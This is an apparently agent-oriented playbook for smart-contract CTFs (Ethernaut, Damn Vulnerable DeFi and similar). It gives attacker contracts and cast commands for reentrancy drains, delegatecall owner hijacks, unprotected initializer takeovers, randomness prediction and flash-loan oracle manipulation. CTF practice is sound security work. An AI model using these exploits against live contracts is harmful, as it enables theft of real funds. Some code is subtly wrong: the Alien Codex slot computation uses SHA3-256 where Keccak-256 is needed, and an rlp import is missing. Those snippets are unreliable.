# Blockchain / smart-contract CTF playbook (EVM / Solidity)

For web3 CTFs (Ethernaut, Capture the Ether, Damn Vulnerable DeFi, DVBA, DVCW, QuillCTF,
Paradigm CTF) and smart-contract bug hunting. Method: understand the goal contract -> read
the target for a vuln class -> write and send an exploit transaction -> claim the flag.

Install: `ensure-tool.py foundry slither mythril web3 solc-select crytic-compile`.
(Foundry = `cast`/`forge`/`anvil`, the primary tool.) **After the foundry install, its
binaries land in `~/.foundry/bin`, which is NOT on a fresh PATH** - export it first:
`export PATH="$HOME/.foundry/bin:$PATH"` (validated: every `forge`/`cast`/`anvil` call
needs this). Use `forge clean && forge build --force` if a stale artifact redeploys old
bytecode; sweep stolen ETH to a concrete funded EOA, not the script DefaultSender.

---

## Step 0 - The CTF infra model
Most on-chain CTFs give you an `nc` handler or a web panel that provides:
1. a per-player **private key** (funded), an **RPC URL**, the **target contract** address,
   and a **Setup** contract address (menu option "1"/connection info),
2. a **flag** option ("3"/get-flag) that returns the flag only when `Setup.isSolved()`
   returns true.
`Setup.sol` (often provided) defines the WIN CONDITION - read `isSolved()` first; it tells
you exactly what state to force (drain a balance, flip a bool, become owner, etc.).
Personalized RPC/keys mean you must actually exploit, not copy a known tx.

---

## Step 1 - Get the source (or decompile)
- Source provided -> read it. On a public chain -> pull from Etherscan / `cast code`.
- Bytecode only -> decompile chain:
  1. `cast code <addr> --rpc-url $RPC > bytecode.hex` - get raw bytecode
  2. **Dedaub** (app.dedaub.com) - best output quality, produces Solidity-like code
  3. **heimdall-rs** - open-source Rust toolkit; decompile + disassemble + decode calldata
  4. **panoramix** - always produces output but may skip complex jump tables
  5. Identify function selectors (first 4 bytes of keccak) -> look up on 4byte.directory
  6. Reconstruct storage layout from SLOAD/SSTORE patterns
- Recover storage: `cast storage <addr> <slot> --rpc-url $RPC` for each slot 0..N.

---

## Step 2 - Triage (route to the right vuln class)

| You see | Vuln class | Section |
|---|---|---|
| `.call{value:}` / `.transfer()` before state update | Reentrancy | 3.1 |
| `delegatecall` to external / proxy pattern | Delegatecall abuse | 3.2 |
| Proxy + impl with mismatched storage vars | Storage collision | 3.3 |
| `tx.origin == owner` check | tx.origin phishing | 3.4 |
| `selfdestruct(payable(addr))` | Force-send ETH | 3.5 |
| Solidity <0.8 without SafeMath / `unchecked{}` | Integer over/underflow | 3.6 |
| Missing modifier / public init / unprotected admin fn | Access control | 3.7 |
| Flash loan pool + spot-price read | Flash loan + oracle manipulation | 3.8 |
| `block.timestamp`/`blockhash`/`prevrandao` as seed | Bad randomness | 3.9 |
| Private state variable | Storage slot reading | 3.10 |
| Signature with no nonce/chainId/deadline | Signature replay | 3.11 |
| Governance token + flash loan available | Governance takeover | 3.12 |
| External call to user-controlled address | Arbitrary external call | 3.13 |
| ERC20 with approve+transferFrom | Token auth bypass | 3.14 |
| CREATE/CREATE2 deployment | Address prediction | 3.15 |
| Calldata offset / ABI encoding tricks | ABI smuggling | 3.16 |

---

## Step 3 - Vuln-class details (find + exploit)

### 3.1 Reentrancy
External call (`.call{value:}`) BEFORE the state update -> re-enter via a fallback and
drain. Variations:
- **Classic**: `withdraw()` sends ETH before `balances[msg.sender] = 0`
- **Cross-function**: `withdraw()` calls attacker, attacker calls `transfer()` which reads
  stale balance
- **Cross-contract**: two contracts share state; reenter through contract B while A's state
  is stale
- **Read-only**: view function reads stale state during callback (used in price oracles)

**Solidity-version gotcha (validated):** on 0.8+ a per-unit `balances[x] -= amount` AFTER
the call hits CHECKED-arithmetic underflow on the reentrant unwind and reverts the whole tx
(panic 0x11). 0.8+ reentrancy is exploitable only when the bookkeeping is inside
`unchecked{}`, sets the balance to zero, or does a full-balance withdrawal. Check the
pragma + the bookkeeping style before assuming a drain works.

```solidity
// Attacker contract
contract Drain {
    IVault vault;
    constructor(address v) { vault = IVault(v); }
    function attack() external payable {
        vault.deposit{value: msg.value}();
        vault.withdraw();
    }
    receive() external payable {
        if (address(vault).balance >= 1 ether) vault.withdraw();
    }
}
```

### 3.2 Delegatecall abuse
`delegatecall` runs callee code in caller's storage context. If a proxy delegatecalls to a
user-controlled address, the attacker's fallback overwrites the proxy's slot 0 (owner).

```solidity
// Attacker deploys a contract whose fallback sets slot 0 = attacker
contract Hijack {
    address public owner; // aligns with proxy's slot 0
    fallback() external { owner = msg.sender; }
}
// Then: proxy.delegateToUser(address(hijack))
```

Ethernaut: Delegation (level 6), Preservation (level 16), Puzzle Wallet (level 24).

### 3.3 Storage collision (proxy patterns)
Proxy and implementation declare state variables in different slots. Write to an
implementation variable that maps to the proxy's `admin`/`implementation` slot.

EIP-1967 uses `keccak256("eip1967.proxy.implementation") - 1` to avoid collision, but
custom proxies often miss this. Check: `cast storage <proxy> 0` to see if slot 0 holds the
owner, then find a code path in the impl that writes to its own slot 0.

Ethernaut: Preservation (level 16), Puzzle Wallet (level 24), Motorbike (level 25).

### 3.4 tx.origin phishing
`require(tx.origin == owner)` is bypassable: trick the owner into calling an attacker
contract, which then calls the victim. `tx.origin` is always the EOA, `msg.sender` is the
direct caller.

```bash
# If YOU are the owner (CTF scenario):
# Deploy an attacker contract that calls victim.changeOwner(attacker)
# Then call your attacker contract - tx.origin = you = owner, msg.sender = attacker
cast send $ATTACKER "exploit()" --private-key $PK --rpc-url $RPC
```

### 3.5 selfdestruct force-send ETH
`selfdestruct(payable(victim))` sends ETH bypassing receive/fallback. Breaks contracts
that assume `address(this).balance` reflects only deposits.

```solidity
contract ForceETH {
    constructor(address payable target) payable {
        selfdestruct(target); // sends all ETH, no callback
    }
}
```

**Post-Dencun gotcha:** `selfdestruct` only fully works in same-tx-deployed contracts.
Otherwise it sends ETH but does NOT destroy the code. CTF challenges may still use it.

### 3.6 Integer over/underflow
Pre-0.8 Solidity wraps silently. `balances[msg.sender] -= amount` with balance=0 underflows
to `2^256 - amount`. Post-0.8 reverts unless inside `unchecked{}`.

**Dynamic array underflow** (Ethernaut Alien Codex): `codex.length--` on empty array
underflows to `2^256 - 1`, giving write access to entire storage via `codex[i]`.

```python
# Compute slot for codex[i] that maps to slot 0 (owner):
import hashlib
array_start = int(hashlib.sha3_256(b'\x00' * 31 + b'\x01').hexdigest(), 16)
index = (2**256 - array_start) % 2**256  # wraps to slot 0
```

### 3.7 Access control
The #1 loss category ($953M in 2024). Missing/wrong modifiers, public initializers,
unprotected `selfdestruct`, constructors that don't execute (pre-0.4.22 naming typo).

```bash
# Check if initialize() has already been called:
cast call $IMPL "initialized()(bool)" --rpc-url $RPC
# If false, call it yourself and become owner:
cast send $IMPL "initialize()" --private-key $PK --rpc-url $RPC
```

Ethernaut: Fallback (1), Fal1out (2), Motorbike (25), Gatekeeper Three (28).

### 3.8 Flash loan + oracle manipulation
Protocol reads spot price from AMM (e.g. `getReserves()` ratio). Exploit:
1. Flash-borrow large amount of token A
2. Swap A for B on the AMM -> skews reserves -> spot price of B drops
3. Interact with victim protocol at manipulated price (buy cheap / borrow more)
4. Reverse swap, repay flash loan, keep profit

```solidity
function exploit() external {
    // 1. Flash borrow
    pool.flashLoan(address(this), token, amount, "");
}
function onFlashLoan(...) external {
    // 2. Swap to skew price
    router.swap(token, amount, ...);
    // 3. Exploit victim at manipulated price
    victim.borrow(collateral, hugeLoan);
    // 4. Reverse swap + repay
    router.swap(otherToken, ..., token);
    token.approve(pool, amount + fee);
}
```

**Governance variant:** flash-borrow governance tokens -> propose+vote -> drain treasury ->
repay. Fix: ERC20Votes with block-based snapshots.

DVD: Unstoppable, Side Entrance, Selfie, Puppet V1/V2/V3, Free Rider.

### 3.9 Bad randomness
`block.timestamp`, `blockhash`, `block.prevrandao` as seed -> predictable. An attacker
contract in the SAME BLOCK sees the same values.

```solidity
// Attacker predicts the "random" value and submits the winning guess
contract CoinFlipAttack {
    function attack(ICoinFlip target) external {
        uint256 factor = 57896044618658097711785492504343953926634992332820282019728792003956564819968;
        uint256 coinFlip = uint256(blockhash(block.number - 1)) / factor;
        bool side = coinFlip == 1;
        target.flip(side); // always correct
    }
}
```

### 3.10 Storage slot reading ("private" is not secret)
`private` only prevents other contracts from reading - anyone can read any slot via
`eth_getStorageAt`.

```bash
cast storage $TARGET 0 --rpc-url $RPC           # slot 0 (usually owner)
cast storage $TARGET 1 --rpc-url $RPC           # slot 1
# For mappings: keccak256(abi.encode(key, slot))
# For dynamic arrays: keccak256(slot) + index
# Packed vars: multiple vars in one 32-byte slot (bool + uint8 + address in slot 2)
cast storage $TARGET 2 --rpc-url $RPC | cut -c 27-66  # extract address from packed slot
```

Ethernaut: Vault (8), Privacy (12).

### 3.11 Signature replay
Missing nonce, missing chain ID, no deadline. Capture a valid signature, replay it.

```bash
# ecrecover returns address(0) on invalid sig - must check for it
cast call $TARGET "verify(bytes32,uint8,bytes32,bytes32)(address)" $hash $v $r $s --rpc-url $RPC
# If no nonce increment: same (v,r,s) works again
```

Fix: EIP-712 typed data + nonce + deadline + chainId.

### 3.12 Governance takeover
Flash-loan governance tokens -> meet quorum -> propose malicious action -> execute. Some
protocols allow propose+vote+execute in one tx if there's no timelock or the timelock is
bypassable (DVD: Selfie, Climber).

### 3.13 Arbitrary external call
A function that calls `target.call(data)` where both are attacker-controlled. Use it to
call any function on any contract as the victim (approve tokens, transfer ownership, etc.).

DVD: Truster (flash loan callback calls arbitrary target).

### 3.14 Token auth bypass (ERC20)
`approve()` + `transferFrom()` bypass direct transfer restrictions. If a contract only
checks `transfer()` in its modifier but not `transferFrom()`, use the two-step flow.

Ethernaut: Naught Coin (15).

### 3.15 Address prediction (CREATE / CREATE2)
`CREATE` address = `keccak256(rlp(sender, nonce))[12:]` - predictable from sender + nonce.
`CREATE2` address = `keccak256(0xff, sender, salt, initCodeHash)[12:]` - fully deterministic.

```python
from eth_abi import encode
from eth_utils import keccak
# CREATE: sender=0xdead, nonce=1
addr = keccak(rlp.encode([bytes.fromhex("dead"), 1]))[12:]
# CREATE2:
addr = keccak(b'\xff' + sender + salt + keccak(initcode))[12:]
```

Ethernaut: Recovery (17), Wallet Mining (DVD 13).

### 3.16 ABI smuggling / calldata tricks
Manually craft calldata with non-standard offsets to bypass selector-based access control.
The function checks `msg.data[4:36]` for allowed selectors, but the actual parameters use
a different offset.

Ethernaut: Switch (29). DVD: ABI Smuggling (15).

```bash
# Manual calldata: set offset to skip past the guard check
cast send $TARGET $(cast calldata "flipSwitch(bytes)" "0x...crafted...") --private-key $PK --rpc-url $RPC
```

---

## Step 4 - Write + send the exploit

**One-liner (simple state change):**
```bash
export RPC=... PK=0x...
cast call  $TARGET "isSolved()(bool)" --rpc-url $RPC       # check win condition
cast send  $TARGET "withdraw()" --private-key $PK --rpc-url $RPC
cast storage $TARGET 0 --rpc-url $RPC   # read slot 0 (e.g. a "private" secret/owner)
```

**Attacker contract (reentrancy, flash loan, same-block randomness):**
```solidity
// Exploit.s.sol
import "forge-std/Script.sol";
contract Exploit is Script {
    function run() external {
        vm.startBroadcast(vm.envUint("PK"));
        Attacker a = new Attacker(target);
        a.pwn{value: 1 ether}();
        vm.stopBroadcast();
    }
}
```
```bash
forge script Exploit.s.sol --rpc-url $RPC --broadcast -vvvv
cast call $SETUP "isSolved()(bool)" --rpc-url $RPC         # confirm win
```

**Foundry cheatcodes (test/local fork):**
```solidity
vm.prank(addr);           // spoof msg.sender for next call
vm.deal(addr, 10 ether);  // set ETH balance
vm.store(addr, slot, val);// write storage slot directly
vm.load(addr, slot);      // read storage slot
vm.warp(timestamp);       // set block.timestamp
vm.roll(blockNum);        // set block.number
vm.createSelectFork(rpc, block); // fork at specific block
```

---

## Step 5 - Static analysis (fast first pass)
`slither <contract>` and `myth analyze <contract>` flag reentrancy, tx.origin, unchecked
calls, access control, and arithmetic automatically. Often names the exact bug before you
read a line of code.

```bash
slither . --detect reentrancy-eth,reentrancy-no-eth,tx-origin,uninitialized-state,arbitrary-send-eth
myth analyze contracts/Target.sol --solc-json mythril.config.json
```

---

## Step 6 - DeFi-specific patterns (DVD / Paradigm)

| Pattern | Trigger | Exploit shape |
|---|---|---|
| Flash loan drain | Pool with spot-price oracle | Borrow -> skew -> profit -> repay |
| Sandwich | Pending swap with no slippage protection | Front-run buy, victim swaps at worse price, back-run sell |
| Governance flash loan | Unsnapshotted voting power | Borrow tokens -> propose+vote+execute in one tx |
| Accounting confusion | `deposit()` uses msg.value but `withdraw()` uses internal balance | Force-send ETH via selfdestruct to desync |
| Callback abuse | Flash loan/ERC721/ERC1155 callbacks | Reenter or call arbitrary targets during callback |
| Proxy init race | Uninitialized UUPS/transparent proxy | Call `initialize()` on implementation directly |
| Bridge exploit | L1/L2 message passing with weak verification | Forge withdrawal proof / manipulate Merkle tree |
| LP manipulation | Low-liquidity Uniswap/Curve pool as price source | Swap to skew reserves -> exploit at manipulated price |

---

## Practice-target map

| Platform | Focus | Difficulty |
|---|---|---|
| Ethernaut (30 levels) | Per-primitive EVM vulns | Beginner-intermediate |
| Capture the Ether | Integer, storage, crypto, EVM | Beginner |
| Damn Vulnerable DeFi v4 (18 challs) | Flash loan, oracle, proxy, governance | Intermediate-hard |
| QuillCTF | Advanced patterns from QuillAudits | Intermediate-hard |
| Paradigm CTF | Complex multi-contract DeFi + EVM puzzles | Hard (48h competition) |
| DVBA / DVCW | Wallet + chain app security | Intermediate |
| EVM Puzzles (fvictorio) | Pure opcode reasoning | Beginner-intermediate |

---

## Discipline
Read `isSolved()` first - it is the objective. Run slither/mythril before hand-reading.
Prefer `cast` one-liners; escalate to a `forge script` attacker contract only when the
exploit needs on-chain code. Check the Solidity pragma before assuming arithmetic wraps.
Record the vuln class + primitive with `ctf-learn record-lesson --category blockchain`.
